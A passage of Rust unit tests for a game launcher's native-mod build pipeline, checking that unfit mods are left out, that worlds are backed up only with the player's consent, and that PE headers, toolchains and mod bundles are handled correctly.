    let Err(Failed::Worlds(stake)) = build(&played, failed.retry().1) else {
        panic!("the mod was dropped without asking")
    };
    assert_eq!(stake.mods, ["earshot"]);
    assert_eq!(stake.worlds, ["Lake"]);
    assert!(
        stake.text.contains("built without earshot") && stake.text.contains("“Lake”"),
        "{}",
        stake.text
    );
    assert!(!backups.exists());
    let now = instances::find_id(&played.id).unwrap();
    assert_eq!(now.version, played.version);
    // Agreed: backed up before the build goes on, which here ends for want of the network.
    assert!(!matches!(
        build(&played, stake.agreed),
        Err(Failed::Worlds(_))
    ));
    assert_eq!(fs::read_dir(backups).unwrap().count(), 1);
    fs::remove_dir_all(folder).unwrap();
}

/// Another instance's build of the same files must not take the place of one that has the mod.
#[test]
fn a_trial_build_without_a_mod_is_another_build() {
    let left = |id: &str, why| LeftOut {
        id: id.into(),
        version: "1".into(),
        why,
    };
    let unfit = |id| left(id, Why::Unfit("changed".into()));
    let all = trial_key("key", &[]);
    let without = trial_key("key", &[unfit("map"), unfit("hud")]);
    assert_ne!(all, without);
    assert_ne!(without, trial_key("key", &[unfit("map")]));
    assert_eq!(without, trial_key("key", &[unfit("hud"), unfit("map")]));
    // Found again without compiling it once more.
    let failed = left("map", Why::DidNotBuild(None));
    assert_eq!(all, trial_key("key", &[failed]));
}

#[test]
fn agreeing_covers_only_the_mods_and_worlds_shown() {
    let _guard = scratch_state();
    let home = dir("agreed-worlds");
    save_world(&home, "First", "earshot");
    save_world(&home, "Second", "greeter");
    let ask = |id: &str, back_up: &BackUp| {
        let left = LeftOut {
            id: id.into(),
            version: "1.0.0".into(),
            why: isolate::Why::DidNotBuild(Some("It broke.".into())),
        };
        match guard_worlds(&home, &[left], &[], "this game", back_up, &|_| {}) {
            Ok(()) => None,
            Err(Failed::Worlds(stake)) => Some(*stake),
            Err(other) => panic!("{other:?}"),
        }
    };
    let backups = || fs::read_dir(home.join("backups")).map_or(0, Iterator::count);
    let first = ask("earshot", &BackUp::Ask).unwrap();
    assert_eq!(
        (&first.worlds[..], backups()),
        (&["First".to_owned()][..], 0)
    );
    assert!(ask("earshot", &first.agreed).is_none());
    assert_eq!(backups(), 1);
    // Another mod, in another world: a new question, and nothing backed up for it.
    let second = ask("greeter", &first.agreed).unwrap();
    assert_eq!(
        (&second.worlds[..], backups()),
        (&["Second".to_owned()][..], 1)
    );
    // The build then starts over: the first answer still counts.
    assert!(ask("earshot", &second.agreed).is_none() && ask("greeter", &second.agreed).is_none());
    // The same mod in a world that wasn't shown.
    save_world(&home, "Third", "earshot");
    assert!(ask("earshot", &second.agreed).is_some());
    fs::remove_dir_all(home).unwrap();
}

#[test]
fn a_kept_build_asks_about_the_worlds_of_every_instance() {
    if !in_own_home("native_mods::tests::a_kept_build_asks_about_the_worlds_of_every_instance") {
        return;
    }
    let _guard = scratch_state();
    let _offline = Operation::with(Err("offline".into()));
    let failed = LeftOut {
        id: "earshot".into(),
        version: "0.3.0".into(),
        why: isolate::Why::DidNotBuild(Some("It broke.".into())),
    };
    backend::Settings::load().allow_native_mods().unwrap();
    let base = "developer-kept-worlds";
    let (folder, version) = kept_build(base, &failed);
    let lease = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
    // Neither an explicit source folder nor a server export inherits
    // the installation-wide switch, even with these exact files cached.
    for target in [Target::Client, Target::Server] {
        let options = BuildOptions {
            external_source: target == Target::Client,
            ..BuildOptions::default()
        };
        assert!(matches!(
            pipeline(&lease, base, &folder, Profile::Optimized, target, options, &|_| {}),
            Err(Failed::Unconsented(ids)) if ids == ["earshot"]
        ));
    }
    let build = |home: &Path, back_up: BackUp| {
        let options = BuildOptions {
            worlds: Some(home),
            back_up,
            ..BuildOptions::default()
        };
        let (profile, target) = (Profile::Optimized, Target::Client);
        trust_native_code();
        pipeline(&lease, base, &folder, profile, target, options, &|_| {})
    };
    // The instance that made it has no world with the mod.
    let first = dir("kept-worlds-first");
    assert_eq!(build(&first, BackUp::Ask).unwrap().version, version);
    let second = dir("kept-worlds-second");
    save_world(&second, "Home", "earshot");
    let Err(Failed::Worlds(stake)) = build(&second, BackUp::Ask) else {
        panic!("the other instance's world must be asked about");
    };
    assert_eq!(
        (&stake.worlds[..], &stake.mods[..]),
        (&["Home".to_owned()][..], &["earshot".to_owned()][..])
    );
    // An update backs them up itself, once the build is there.
    let later = BackUp::Later(Box::new(stake.agreed.clone()));
    assert_eq!(build(&second, later).unwrap().version, version);
    assert!(!second.join("backups").exists());
    let built = build(&second, stake.agreed).unwrap();
    assert_eq!((built.version, built.left_out), (version, vec![failed]));
    assert_eq!(fs::read_dir(second.join("backups")).unwrap().count(), 1);
    for used in [folder, first, second] {
        fs::remove_dir_all(used).unwrap();
    }
}

/// It is left out like any other, so the build goes on without it, and a world saved with it is
/// asked about first.
#[test]
fn a_mod_whose_cargo_toml_is_refused_does_not_stop_the_others() {
    if !in_own_home(
        "native_mods::tests::a_mod_whose_cargo_toml_is_refused_does_not_stop_the_others",
    ) {
        return;
    }
    backend::Settings::load().allow_native_mods().unwrap();
    let _guard = scratch_state();
    let _offline = Operation::with(Err("offline".into()));
    let base = "developer-refused-project";
    let failed = LeftOut {
        id: "earshot".into(),
        version: "0.3.0".into(),
        why: isolate::Why::DidNotBuild(None),
    };
    let (folder, _) = kept_build(base, &failed);
    fs::write(folder.join("earshot/Cargo.toml"), "[dependencies]\n").unwrap();
    let lease = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
    let home = dir("refused-project-home");
    let build = |target| {
        let options = BuildOptions {
            worlds: Some(&home),
            ..BuildOptions::default()
        };
        let profile = Profile::Optimized;
        trust_native_code();
        pipeline(&lease, base, &folder, profile, target, options, &|_| {})
    };
    let Err(Failed::Mods {
        left, compiling, ..
    }) = build(Target::Client)
    else {
        panic!("the mod must be left out");
    };
    assert_eq!((left.len(), &*left[0].id, compiling), (1, "earshot", false));
    assert!(left[0].label().contains("no package name"));
    // A server export leaves nothing out.
    assert!(matches!(build(Target::Server), Err(Failed::Other(_))));
    save_world(&home, "Home", "earshot");
    assert!(matches!(build(Target::Client), Err(Failed::Worlds(_))));
    for used in [folder, home] {
        fs::remove_dir_all(used).unwrap();
    }
}

/// #24310: when every native mod doesn't fit and the player builds
/// without them, the retry builds the stock game with them left out
/// instead of dead-ending: `pipeline` no longer answers
/// `Failed::Nothing` when mods were left out, so `isolated` returns
/// the build with the left-out mods recorded on it.
#[test]
fn building_without_the_unfit_mods_builds_the_stock_game() {
    if !in_own_home("native_mods::tests::building_without_the_unfit_mods_builds_the_stock_game") {
        return;
    }
    let _guard = scratch_state();
    let _offline = Operation::with(Err("offline".into()));
    backend::Settings::load().allow_native_mods().unwrap();
    let base = "developer-skip-all";
    let unfit = LeftOut {
        id: "earshot".into(),
        version: "0.3.0".into(),
        why: isolate::Why::Unfit("earshot doesn't fit".into()),
    };
    let (folder, version) = kept_build(base, &unfit);
    let lease = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
    let mut calls = 0;
    let result = isolated(
        |skip| {
            calls += 1;
            if skip.is_empty() {
                return Err(Failed::Mods {
                    left: vec![unfit.clone()],
                    error: "earshot doesn't fit".into(),
                    compiling: false,
                    grouped: false,
                });
            }
            trust_native_code();
            pipeline(
                &lease,
                base,
                &folder,
                Profile::Optimized,
                Target::Client,
                BuildOptions {
                    skip,
                    ..BuildOptions::default()
                },
                &|_| {},
            )
        },
        &|_| {},
    );
    let built = result.unwrap();
    assert_eq!(built.version, version);
    assert_eq!(built.left_out, [unfit]);
    assert_eq!(calls, 2);
    fs::remove_dir_all(folder).unwrap();
}

#[test]
fn a_mod_saved_into_a_world_is_never_switched_off_without_the_players_choice() {
    use horizon_platform::mod_package::sdk::{INDEX, SCHEMA};
    let _guard = scratch_state();
    let home = dir("guard-worlds");
    save_world(&home, "Home", "greeter");
    let left = |why| LeftOut {
        id: "greeter".into(),
        version: "1.0.0".into(),
        why,
    };
    let build = "nightly-2026-11-20 (9a8b7c6)";
    // A mod that fit but didn't compile goes through the same rule as one that doesn't fit.
    for (why, headline, unbuilt) in [
        (
            isolate::Why::DidNotBuild(Some("It broke.".into())),
            "greeter didn't build on nightly-2026-11-20 (9a8b7c6).",
            vec!["greeter".to_owned()],
        ),
        (
            isolate::Why::Unfit("why".into()),
            "greeter doesn't fit nightly-2026-11-20 (9a8b7c6).",
            vec![],
        ),
    ] {
        let stopped = guard_worlds(&home, &[left(why)], &[], build, &BackUp::Ask, &|_| {});
        let Err(Failed::Worlds(stake)) = stopped else {
            panic!("a world saved with the mod must stop the build");
        };
        assert!(stake.text.starts_with(headline), "{}", stake.text);
        assert_eq!(stake.worlds, ["Home"]);
        assert_eq!(stake.mods, ["greeter"]);
        assert_eq!(stake.unbuilt, unbuilt);
        assert_eq!(stake.backups, home.join("backups"));
        assert!(
            !home.join("backups").exists(),
            "nothing is backed up unasked"
        );
    }
    let pin = format!("{:x}", Sha256::digest(home.to_string_lossy().as_bytes()))[..40].to_owned();
    let sdk = root().join("sdk").join(&pin);
    fs::create_dir_all(sdk.parent().unwrap()).unwrap();
    fs::create_dir(&sdk).unwrap();
    fs::write(
        sdk.join(INDEX),
        serde_json::json!({
            "schema": SCHEMA,
            "build": {
                "commit": pin, "game": "26.3", "date": "2026-11-22",
                "nightly": "nightly-2026-11-22"
            }
        })
        .to_string(),
    )
    .unwrap();
    let verdict = fit::Verdict::NoList {
        made_for: pin,
        why: None,
        age: fit::Age::Newer,
    };
    let stopped = guard_worlds(
        &home,
        &[left(isolate::Why::Newer(fit::line(
            "greeter", &verdict, build,
        )))],
        &[("greeter".into(), verdict)],
        build,
        &BackUp::Ask,
        &|_| {},
    );
    fs::remove_dir_all(sdk).unwrap();
    let Err(Failed::Worlds(stake)) = stopped else {
        panic!("a world saved with the newer mod must stop the build");
    };
    assert_eq!(stake.worlds, ["Home"]);
    assert!(
        stake.text.contains("Opening it without greeter"),
        "{}",
        stake.text
    );
    assert!(
        stake.text.ends_with(
            "Update this instance to the Nov 22 update to use it: instance settings, Installation, Game version."
        ),
        "{}",
        stake.text
    );

    // A mod that failed to compile but is in no world isn't part of the stop.
    let Err(Failed::Worlds(stake)) = guard_worlds(
        &home,
        &[left(isolate::Why::DidNotBuild(Some("It broke.".into()))), {
            let mut other = left(isolate::Why::DidNotBuild(Some("It broke.".into())));
            other.id = "elsewhere".into();
            other
        }],
        &[],
        build,
        &BackUp::Ask,
        &|_| {},
    ) else {
        panic!("a world saved with the mod must stop the build");
    };
    assert_eq!(stake.mods, ["greeter"]);
    assert_eq!(stake.unbuilt, ["greeter"]);
    // Chosen: the world is backed up first, then the build may go on without the mod.
    let said = std::cell::RefCell::new(Vec::new());
    guard_worlds(
        &home,
        &[left(isolate::Why::DidNotBuild(Some("It broke.".into())))],
        &[],
        build,
        &BackUp::All,
        &|step| said.borrow_mut().push(step),
    )
    .unwrap();
    assert_eq!(fs::read_dir(home.join("backups")).unwrap().count(), 1);
    assert!(matches!(said.borrow().as_slice(), [Step::BackedUp(_)]));
    // A mod no world was saved with is switched off with no question.
    let other = LeftOut {
        id: "other".into(),
        version: "1.0.0".into(),
        why: isolate::Why::DidNotBuild(Some("It broke.".into())),
    };
    assert!(guard_worlds(&home, &[other], &[], build, &BackUp::Ask, &|_| {}).is_ok());
    fs::remove_dir_all(home).unwrap();
}

/// #24312: several plainly-unfit mods saved into one world warn once for
/// that world instead of repeating the full paragraph per mod.
#[test]
fn several_unfit_mods_in_one_world_warn_once_per_world() {
    let _guard = scratch_state();
    let home = dir("guard-worlds-grouped");
    let world = home.join("saves").join("Home");
    fs::create_dir_all(&world).unwrap();
    let record = |id: &str| {
        Tag::compound([
            ("ModId", Tag::String(id.into())),
            ("ModVersion", Tag::String("1.0.0".into())),
        ])
    };
    let level = Tag::compound([
        (
            "Data",
            Tag::compound([("LevelName", Tag::String("Home".into()))]),
        ),
        (
            "fml",
            Tag::compound([(
                "LoadingModList",
                Tag::List(vec![record("greeter"), record("other")]),
            )]),
        ),
    ]);
    let bytes = nbt::write_named(
        &nbt::NamedTag {
            name: "".into(),
            tag: level,
        },
        Limits::default(),
    )
    .unwrap();
    fs::write(world.join("level.dat"), bytes).unwrap();
    // A second world holding only greeter: its warning must survive
    // greeter's Home paragraph being grouped with other's.
    let solo = home.join("saves").join("Solo");
    fs::create_dir_all(&solo).unwrap();
    let solo_level = Tag::compound([
        (
            "Data",
            Tag::compound([("LevelName", Tag::String("Solo".into()))]),
        ),
        (
            "fml",
            Tag::compound([("LoadingModList", Tag::List(vec![record("greeter")]))]),
        ),
    ]);
    fs::write(
        solo.join("level.dat"),
        nbt::write_named(
            &nbt::NamedTag {
                name: "".into(),
                tag: solo_level,
            },
            Limits::default(),
        )
        .unwrap(),
    )
    .unwrap();
    let left = |id: &str, why| LeftOut {
        id: id.into(),
        version: "1.0.0".into(),
        why,
    };
    let stopped = guard_worlds(
        &home,
        &[
            left("greeter", isolate::Why::Unfit("why".into())),
            left("other", isolate::Why::OtherVersion),
        ],
        &[],
        "nightly-2026-11-20 (9a8b7c6)",
        &BackUp::Ask,
        &|_| {},
    );
    let Err(Failed::Worlds(stake)) = stopped else {
        panic!("a world saved with the mods must stop the build");
    };
    // Directory order differs by platform; both worlds are at stake.
    assert_eq!(stake.worlds.len(), 2);
    assert!(stake.worlds.contains(&"Home".to_string()));
    assert!(stake.worlds.contains(&"Solo".to_string()));
    assert_eq!(stake.mods, ["greeter", "other"]);
    assert!(
        stake.text.contains("greeter and other don't fit"),
        "{}",
        stake.text
    );
    assert_eq!(
        stake.text.matches("Opening it without them").count(),
        1,
        "{}",
        stake.text
    );
    // Greeter's Solo world keeps its own warning even though greeter
    // is covered by Home's grouped paragraph.
    assert!(stake.text.contains("Solo"), "{}", stake.text);
    assert!(
        stake.text.contains("Opening it without greeter"),
        "{}",
        stake.text
    );
    fs::remove_dir_all(home).unwrap();
}

/// A grouped world only suppresses plain-unfit mods; Newer and DidNotBuild
/// mods saved into the same world still keep their per-mod paragraphs.
#[test]
fn grouped_world_still_names_newer_and_unbuilt_mods() {
    let _guard = scratch_state();
    let home = dir("guard-worlds-grouped-mixed");
    let world = home.join("saves").join("Home");
    fs::create_dir_all(&world).unwrap();
    let record = |id: &str| {
        Tag::compound([
            ("ModId", Tag::String(id.into())),
            ("ModVersion", Tag::String("1.0.0".into())),
        ])
    };
    let level = Tag::compound([
        (
            "Data",
            Tag::compound([("LevelName", Tag::String("Home".into()))]),
        ),
        (
            "fml",
            Tag::compound([(
                "LoadingModList",
                Tag::List(vec![record("a"), record("b"), record("c"), record("d")]),
            )]),
        ),
    ]);
    fs::write(
        world.join("level.dat"),
        nbt::write_named(
            &nbt::NamedTag {
                name: "".into(),
                tag: level,
            },
            Limits::default(),
        )
        .unwrap(),
    )
    .unwrap();
    let left = |id: &str, why| LeftOut {
        id: id.into(),
        version: "1.0.0".into(),
        why,
    };
    let stopped = guard_worlds(
        &home,
        &[
            left("a", isolate::Why::Unfit("why".into())),
            left("b", isolate::Why::OtherVersion),
            left("c", isolate::Why::Newer("newer".into())),
            left("d", isolate::Why::DidNotBuild(Some("It broke.".into()))),
        ],
        &[],
        "nightly-2026-11-20 (9a8b7c6)",
        &BackUp::Ask,
        &|_| {},
    );
    let Err(Failed::Worlds(stake)) = stopped else {
        panic!("a world saved with the mods must stop the build");
    };
    assert!(stake.text.contains("a and b don't fit"), "{}", stake.text);
    assert!(
        stake.text.contains("Opening it without c"),
        "{}",
        stake.text
    );
    assert!(
        stake.text.contains("Opening it without d"),
        "{}",
        stake.text
    );
    assert!(
        stake
            .text
            .split("\n\n")
            .any(|p| p.contains("Opening it without c") && p.contains("Home")),
        "{}",
        stake.text
    );
    assert!(
        stake
            .text
            .split("\n\n")
            .any(|p| p.contains("Opening it without d") && p.contains("Home")),
        "{}",
        stake.text
    );
    fs::remove_dir_all(home).unwrap();
}

/// Grouping is keyed by world path, not display name: a second folder with
/// the same LevelName is not suppressed by the grouped world.
#[test]
fn grouped_world_does_not_suppress_another_world_with_same_display_name() {
    let _guard = scratch_state();
    let home = dir("guard-worlds-grouped-same-name");
    let record = |id: &str| {
        Tag::compound([
            ("ModId", Tag::String(id.into())),
            ("ModVersion", Tag::String("1.0.0".into())),
        ])
    };
    let write_world = |folder: &str, mods: &[&str]| {
        let dir = home.join("saves").join(folder);
        fs::create_dir_all(&dir).unwrap();
        let level = Tag::compound([
            (
                "Data",
                Tag::compound([("LevelName", Tag::String("Home".into()))]),
            ),
            (
                "fml",
                Tag::compound([(
                    "LoadingModList",
                    Tag::List(mods.iter().map(|m| record(m)).collect()),
                )]),
            ),
        ]);
        fs::write(
            dir.join("level.dat"),
            nbt::write_named(
                &nbt::NamedTag {
                    name: "".into(),
                    tag: level,
                },
                Limits::default(),
            )
            .unwrap(),
        )
        .unwrap();
    };
    write_world("A", &["greeter", "other"]);
    write_world("B", &["greeter"]);
    let left = |id: &str, why| LeftOut {
        id: id.into(),
        version: "1.0.0".into(),
        why,
    };
    let stopped = guard_worlds(
        &home,
        &[
            left("greeter", isolate::Why::Unfit("why".into())),
            left("other", isolate::Why::OtherVersion),
        ],
        &[],
        "nightly-2026-11-20 (9a8b7c6)",
        &BackUp::Ask,
        &|_| {},
    );
    let Err(Failed::Worlds(stake)) = stopped else {
        panic!("worlds saved with the mods must stop the build");
    };
    assert!(
        stake.text.contains("greeter and other don't fit"),
        "{}",
        stake.text
    );
    assert!(
        stake.text.contains("Opening it without greeter"),
        "{}",
        stake.text
    );
    fs::remove_dir_all(home).unwrap();
}

/// #24312: a grouped refusal is returned as-is when the retry then has
/// nothing left to build, without per-mod labels repeated above it.
#[test]
fn a_grouped_refusal_is_not_prefaced_with_per_mod_labels() {
    let _guard = scratch_state();
    let grouped = "2 mods aren't compatible with the Dec 13 update.\nEarshot and Greeter haven't been updated for this version. Details are in the build log.";
    let result = isolated(
        |skip| {
            if skip.is_empty() {
                return Err(Failed::Mods {
                    left: vec![LeftOut {
                        id: "earshot".into(),
                        version: "1.0.0".into(),
                        why: isolate::Why::Unfit("why".into()),
                    }],
                    error: grouped.to_string(),
                    compiling: false,
                    grouped: true,
                });
            }
            Err(Failed::Nothing)
        },
        &|_| {},
    );
    let Failed::Other(text) = result.unwrap_err() else {
        panic!("the grouped refusal passes through alone");
    };
    assert_eq!(text, grouped);
}

#[test]
fn isolation_bounds_recompiles_and_keeps_the_failure() {
    let _guard = scratch_state();
    let mut attempts = 0;
    let result = isolated(
        |skip| {
            attempts += 1;
            assert_eq!(skip.len(), attempts - 1);
            Err(Failed::Mods {
                left: vec![LeftOut {
                    id: format!("broken_{attempts}"),
                    version: "1.0.0".into(),
                    why: isolate::Why::OtherVersion,
                }],
                error: "compiler failure".into(),
                compiling: true,
                grouped: false,
            })
        },
        &|_| {},
    );
    let error = String::from(result.unwrap_err());
    assert_eq!(attempts, COMPILE_RETRIES + 1);
    assert!(error.contains("broken_1 was left out"), "{error}");
    assert!(error.ends_with("compiler failure"), "{error}");
}

#[test]
fn pe_machine_reads_the_architecture_after_validating_both_headers() {
    let dir = dir("pe-machine");
    let executable = dir.join("game.exe");
    let mut image = vec![0; 70];
    image[..2].copy_from_slice(b"MZ");
    image[0x3c..0x40].copy_from_slice(&64_u32.to_le_bytes());
    image[64..68].copy_from_slice(b"PE\0\0");
    image[68..70].copy_from_slice(&rust_toolchain::WINDOWS_ARM64_MACHINE.to_le_bytes());
    fs::write(&executable, &image).unwrap();
    assert_eq!(pe_machine(&executable).unwrap(), 0xaa64);

    image[64] = b'X';
    fs::write(&executable, image).unwrap();
    assert!(pe_machine(&executable)
        .unwrap_err()
        .contains("missing PE signature"));
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn windows_build_platform_follows_the_selected_games_pe_machine() {
    let x64 = windows_build_platform(
        rust_toolchain::WINDOWS_X64_MACHINE,
        rust_toolchain::WINDOWS_X64_TARGET,
    )
    .unwrap();
    assert_eq!(x64.target, Some(rust_toolchain::WINDOWS_X64_TARGET));
    assert_eq!(x64.machine, Some(rust_toolchain::WINDOWS_X64_MACHINE));
    assert_eq!(x64.cache_key(), Some("windows-x64-gnu-runtime-v1"));

    let arm64 = windows_build_platform(
        rust_toolchain::WINDOWS_ARM64_MACHINE,
        rust_toolchain::WINDOWS_ARM64_TARGET,
    )
    .unwrap();
    assert_eq!(arm64.target, Some(rust_toolchain::WINDOWS_ARM64_TARGET));
    assert_eq!(arm64.machine, Some(rust_toolchain::WINDOWS_ARM64_MACHINE));
    assert_eq!(
        arm64.cache_key(),
        Some(rust_toolchain::WINDOWS_ARM64_TARGET)
    );

    assert!(windows_build_platform(
        rust_toolchain::WINDOWS_X64_MACHINE,
        rust_toolchain::WINDOWS_ARM64_TARGET,
    )
    .is_err());
    assert!(windows_build_platform(
        rust_toolchain::WINDOWS_ARM64_MACHINE,
        rust_toolchain::WINDOWS_X64_TARGET,
    )
    .is_err());
    assert!(windows_build_platform(0xa641, rust_toolchain::WINDOWS_ARM64_TARGET).is_err());
}

#[test]
fn client_runtime_reuses_base_resources_but_server_exports_remain_standalone() {
    let source = dir("resource-base");
    let client = dir("resource-client");
    let server = dir("resource-server");
    fs::create_dir_all(source.join(".local/horizon-client/26.3")).unwrap();
    fs::write(source.join(".local/horizon-client/26.3/data"), b"prepared").unwrap();
    fs::write(source.join("horizon-ctl"), b"control").unwrap();
    copy_base(&source, &client, Target::Client, true).unwrap();
    copy_base(&source, &server, Target::Server, false).unwrap();
    assert!(!client.join(".local").exists());
    assert_eq!(fs::read(client.join("horizon-ctl")).unwrap(), b"control");
    assert_eq!(
        fs::read(server.join(".local/horizon-client/26.3/data")).unwrap(),
        b"prepared"
    );
    for path in [source, client, server] {
        fs::remove_dir_all(path).unwrap();
    }
}

#[test]
fn a_rebuild_excludes_the_engine_and_unsupported_build_artifacts() {
    use std::ffi::OsStr;
    for own in [
        backend::CLIENT,
        ".installed",
        "native-mods.json",
        "native-data",
    ] {
        assert!(!carried_over(OsStr::new(own), Target::Client), "{own}");
    }
    for kept in ["horizon-ctl", "resources", "LICENSE"] {
        assert!(carried_over(OsStr::new(kept), Target::Client), "{kept}");
    }
    // A server build keeps neither the game's own binary nor a stale `horizon-engine` the
    // base shipped, which would run unmodded beside the built one.
    let engine = Target::Server.binary();
    assert!(
        !carried_over(OsStr::new(&engine), Target::Server),
        "{engine}"
    );
    assert!(!carried_over(OsStr::new(backend::CLIENT), Target::Server));
    assert!(carried_over(OsStr::new("resources"), Target::Server));
}

/// Takes the shared test lock after checking that settings, build log and builds resolve
/// under the lib tests' scratch home, never a real install (no env changes: they race). A
/// home the developer set with `HORIZON_LAUNCHER_HOME` / `HORIZON_HOME` is theirs to choose.
pub(super) fn scratch_state() -> std::sync::MutexGuard<'static, ()> {
    let scratch = crate::data_location::test_home();
    let set = |name| std::env::var_os(name).is_some();
    if !set("HORIZON_LAUNCHER_HOME") {
        assert!(
            backend::data_dir().starts_with(&scratch),
            "settings outside the scratch home"
        );
        assert!(
            backend::build_dir().starts_with(&scratch),
            "builds outside the scratch home"
        );
    }
    if !set("HORIZON_HOME") {
        assert!(
            backend::game_home().starts_with(&scratch),
            "game outside the scratch home"
        );
    }
    TEST_STATE.lock().unwrap_or_else(|e| e.into_inner())
}

pub(super) fn dir(name: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("horizon-native-{name}-{}", std::process::id()));
    let _ = fs::remove_dir_all(&d);
    fs::create_dir_all(&d).unwrap();
    d
}

/// The launcher's toolchain in `dir` for every host it ships one for: the build commands are
/// checked for each host on whichever machine runs the tests, not only for its own.
pub(super) fn toolchains(dir: impl Into<PathBuf>) -> Vec<Toolchain> {
    let dir = dir.into();
    rust_toolchain::hosts()
        .iter()
        .map(|host| Toolchain {
            dir: dir.clone(),
            host,
        })
        .collect()
}

fn project_manifest(id: &str, version: &str, horizon: &str, mixins: &str) -> String {
    format!(
        "id='{id}'\nname='{id}'\nversion='{version}'\napi='0.2'\ncapabilities=['registries']\n[native]\ngame='26.3'\nhorizon='{horizon}'\nmixins='{mixins}'\n"
    )
}

pub(super) fn write_bundle(project: &Path, id: &str, helper: &str) {
    fs::create_dir_all(project.join("src")).unwrap();
    fs::write(
        project.join(NATIVE_MANIFEST),
        project_manifest(id, "0.1.0", A, B),
    )
    .unwrap();
    fs::write(
        project.join("Cargo.toml"),
        "[package]\nname='example'\nversion='9.0.0'\n[dependencies]\nhorizon-client='0.1'\n",
    )
    .unwrap();
    fs::write(project.join("src/lib.rs"), helper).unwrap();
}

#[test]
fn mixins_input_materializes_modules_without_changing_the_download() {
    let root = dir("mixins-area-input");
    let source = root.join("download");
    let prepared = root.join("prepared");
    let src = source.join("crates/horizon-client/src");
    let area = src.join("game/items");
    let hooks = src.join("game/native_hooks");
    fs::create_dir_all(&area).unwrap();
    fs::create_dir_all(&hooks).unwrap();
    let game = "struct Game; mod native_hooks;\ninclude!(concat!(env!(\"OUT_DIR\"), \"/game_modules.rs\"));\n";
    let native = "include!(concat!(env!(\"OUT_DIR\"), \"/native_hook_modules.rs\"));\n";
    let helper = "use super::*; impl Game { fn area_helper(&mut self) {} }";
    fs::write(src.join("game.rs"), game).unwrap();
    fs::write(area.join(".game-area"), "").unwrap();
    fs::write(area.join("using_item.rs"), helper).unwrap();
    fs::write(hooks.join("mod.rs"), native).unwrap();
    fs::write(
        hooks.join("base.rs"),
        "use super::super::*; impl Game { fn native_helper(&mut self) {} }",
    )
    .unwrap();
    prepare_mixins_source(&source, &prepared).unwrap();
    // External tools parse ordinary mod declarations, without our expansion pass.
    fn modules(path: &Path) -> Vec<String> {
        syn::parse_file(&fs::read_to_string(path).unwrap())
            .unwrap()
            .items
            .into_iter()
            .filter_map(|item| match item {
                syn::Item::Mod(module) => Some(module.ident.to_string()),
                _ => None,
            })
            .collect()
    }
    let output = prepared.join("crates/horizon-client/src");
    assert!(modules(&output.join("game.rs")).contains(&"using_item".into()));
    assert_eq!(modules(&output.join("game/native_hooks/mod.rs")), ["base"]);
    assert_eq!(
        fs::read_to_string(output.join("game/items/using_item.rs")).unwrap(),
        helper
    );
    assert_eq!(fs::read_to_string(src.join("game.rs")).unwrap(), game);
    assert_eq!(fs::read_to_string(hooks.join("mod.rs")).unwrap(), native);
    let first = fs::read(output.join("game.rs")).unwrap();
    // A failed older preparation may have left an area that the next source no longer has.
    let stale_area = output.join("game/removed");
    fs::create_dir_all(&stale_area).unwrap();
    fs::write(stale_area.join(".game-area"), "").unwrap();
    fs::write(stale_area.join("old.rs"), "fn old() {}").unwrap();
    prepare_mixins_source(&source, &prepared).unwrap();
    assert!(!stale_area.exists());
    assert_eq!(fs::read(output.join("game.rs")).unwrap(), first);
    let invalid = src.join("game/unmarked");
    fs::create_dir_all(&invalid).unwrap();
    fs::write(invalid.join("misplaced.rs"), "fn misplaced() {}").unwrap();
    let error = prepare_mixins_source(&source, &prepared).unwrap_err();
    assert!(error.contains("missing .game-area marker"), "{error}");
    assert!(!prepared.exists());
    assert!(invalid.exists());
    fs::remove_dir_all(root).unwrap();
}

#[test]
fn horizon_mixins_finds_the_launchers_cargo() {
    for rust in toolchains("/rust/1.99.1-x") {
        horizon_mixins_finds(&rust);
    }
}

fn horizon_mixins_finds(rust: &Toolchain) {
    let cmd = apply(
        rust,
        Path::new("/tools/horizon-mixins"),
        Path::new("/src"),
        Path::new("/mods"),
        Path::new("/out"),
    );
    let path = cmd
        .get_envs()
        .find(|(k, _)| *k == "PATH")
        .and_then(|(_, v)| v)
        .unwrap();
    assert_eq!(
        std::env::split_paths(path).next(),
        Some(rust.dir.join("bin"))
    );
    assert_eq!(
        cmd.get_args().collect::<Vec<_>>(),
        [
            "apply",
            "--workspace",
            "/src",
            "--mods",
            "/mods",
            "--out",
            "/out"
        ]
    );
}

#[test]
fn retired_native_fields_are_refused_before_bundle_projection() {
    let root = dir("retired-native-fields");
    write_bundle(&root, "alpha", "");
    for field in ["injection", "internals"] {
        fs::write(
            root.join(NATIVE_MANIFEST),
            project_manifest("alpha", "1", A, B) + &format!("[[native.{field}]]\n"),
        )
        .unwrap();
        let error = bundles(&root).unwrap_err();
        assert!(error.contains("unknown field"), "{error}");
        assert!(error.contains(field), "{error}");
    }
    fs::remove_dir_all(root).unwrap();
}

#[test]
fn a_folder_is_one_bundle_or_a_folder_of_them() {
    let one = dir("one");
    write_bundle(&one, "hello", "fn hook() {}");
    let found = bundles(&one).unwrap();
    assert_eq!(
        (
            found[0].manifest.id.as_str(),
            found[0].manifest.version.as_str()
        ),
        ("hello", "0.1.0")
    );
    let many = dir("many");
    write_bundle(&many.join("b"), "beta", "fn hook() {}");
    write_bundle(&many.join("a"), "alpha", "fn hook() {}");
    fs::create_dir_all(many.join("notes")).unwrap();
    let ids: Vec<String> = bundles(&many)
        .unwrap()
        .into_iter()
        .map(|b| b.manifest.id)
        .collect();
    assert_eq!(ids, ["alpha", "beta"]);
    assert!(bundles(&many.join("notes")).is_err());
}

pub(super) const A: &str = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
pub(super) const B: &str = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";

fn write_native(at: &Path, id: &str, horizon: &str, mixins: &str) {
    write_bundle(at, id, "pub fn marker() {}\n");
    fs::write(
        at.join(NATIVE_MANIFEST),
        project_manifest(id, "0.3.0", horizon, mixins),
    )
    .unwrap();
}

#[test]
fn a_mod_with_unknown_mixins_is_only_left_out_beside_others() {
    let root = dir("unknown-mixins");
    let unknown = "c".repeat(40);
    for (id, mixins) in [
        ("known", A),
        ("newer", B),
        ("odd", &*unknown),
        ("odd_too", &*unknown),
        ("other_odd", &*"d".repeat(40)),
    ] {
        write_native(&root.join(id), id, A, mixins);
    }
